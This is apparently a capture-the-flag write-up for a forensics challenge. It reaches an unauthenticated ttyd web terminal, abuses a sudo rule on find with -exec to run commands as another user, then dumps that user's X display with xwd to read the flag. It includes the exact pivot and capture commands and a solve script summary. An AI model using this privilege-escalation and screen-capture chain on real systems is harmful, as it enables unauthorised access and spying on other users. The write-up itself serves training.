# Broken Screen

## Category
Forensics (X11 framebuffer / web-terminal pivot)

## Summary
The challenge host exposes a **ttyd** web terminal over HTTPS (`/token` returns an
empty token, so it is unauthenticated). Logging in drops you into an unprivileged
`player` shell inside a container whose "physical screen is broken". However the
owner's X server — `Xvfb :1 -screen 0 1280x720x24 -noreset` running as user
`xsrv` — is still alive, and the flag is painted as text into the **root-window
background pixmap** (`_XSETROOT_ID` → pixmap `0x200007`). There are no X client
windows (`xwininfo -root -tree` shows 0 children), so the information lives in the
X framebuffer itself.

`player` is granted `(xsrv) NOPASSWD: /usr/bin/find`. `find` allows `-exec`, so it
is a GTFOBins-style pivot to run commands as `xsrv`. With `xsrv`'s
`~/.Xauthority` and `DISPLAY=:1`, `xwd -root` dumps the root window and the flag
is read directly from the captured image.

`/home/xsrv/flag.txt` is a decoy containing `LMC{nice_try_this_is_not_the_flag}}`;
the real flag is only on the broken screen.

## Steps
1. Fetch the landing page: it is `ttyd -p 8080 ... bash -l`, title *ttyd - Terminal*.
   `GET /token` returns `{"token": ""}` → no auth.
2. Connect to `wss://broken-screen-tk.ctf-challenges.xyz/ws` with the **`tty`**
   WebSocket subprotocol. The first client message is
   `{"AuthToken":"","columns":…,"rows":…}`; then client→server frames are
   prefixed `'0'` for stdin (server→client `'0'` = output, `'1'` = title,
   `'2'` = preferences).
3. Shell identity: `uid=1001(player)`, home `/home/player`, no flag there.
   `/proc` is `hidepid=invisible`; the only visible processes are ttyd and the
   player shells.
4. Environment recon shows `Xvfb :1` artifacts: `/tmp/.X1-lock`, `/tmp/.X11-unix`,
   and user `xsrv` (`/home/xsrv`, mode 700). `sudo -n -l` shows:
   `(xsrv) NOPASSWD: /usr/bin/find`.
5. Use `find -exec` to execute commands as `xsrv`:
   `sudo -u xsrv /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash -c '...' \;`
   Confirm: `uid=1002(xsrv)`. `/home/xsrv/flag.txt` reads
   `LMC{nice_try_this_is_not_the_flag}}` — a decoy.
6. As `xsrv`, with `DISPLAY=:1` and `XAUTHORITY=/home/xsrv/.Xauthority`:
   - `xwininfo -root -tree` → root window `0x21f`, **0 children** (no app windows).
   - `xprop -root` → `_XSETROOT_ID(PIXMAP): pixmap id # 0x200007`.
   - `xwd -root -silent -out /tmp/root.xwd` and `convert /tmp/root.xwd /tmp/root.png`.
7. Chmod the PNG world-readable and exfiltrate it over the same websocket shell as
   `base64 -w0 /tmp/root.png`.
8. The 1280×720 image shows white text on a dark background:
   **`LMC{xwd_r00t_w1nd0w}`**.

### Cross-checks / proof
- Two capture paths were used: `xwd -root | convert` and ImageMagick
  `import -window root`. `compare -metric AE` between the two PNGs returned **0**
  (pixel-identical).
- A fresh websocket session re-ran the `xwd | convert` pipeline and produced a
  byte-identical PNG: `md5 1940f43e801f825ec58fe74571a8a984`.
- The captured image is stored as `screen.png` in this directory (12,806 bytes,
  md5 `1940f43e801f825ec58fe74571a8a984`).
- No OCR engine was required; the flag is rendered large and legible, and the
  glyphs were verified at 250% zoom (`0` vs `o`, `1` vs `l`).

## Reproduce
```bash
cd CTF-mekonglance/forensics/2
python3 solve.py
# -> [+] Saved 12806 bytes to screen.png (md5 1940f43e801f825ec58fe74571a8a984)
# -> [+] FLAG: LMC{xwd_r00t_w1nd0w}
```

`solve.py` performs the whole chain automatically: ttyd websocket handshake →
`sudo find -exec` pivot to `xsrv` → `xwd -root` capture of `:1` → base64
exfiltration → hash check against the verified framebuffer.

Manual equivalent (inside the web shell):
```bash
# pivot
sudo -u xsrv /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash -c '
  export DISPLAY=:1 XAUTHORITY=/home/xsrv/.Xauthority
  xwd -root -silent -out /tmp/root.xwd
  convert /tmp/root.xwd /tmp/root.png
  chmod 644 /tmp/root.png' \;
# exfiltrate
base64 -w0 /tmp/root.png
```

## Flag
`LMC{xwd_r00t_w1nd0w}`
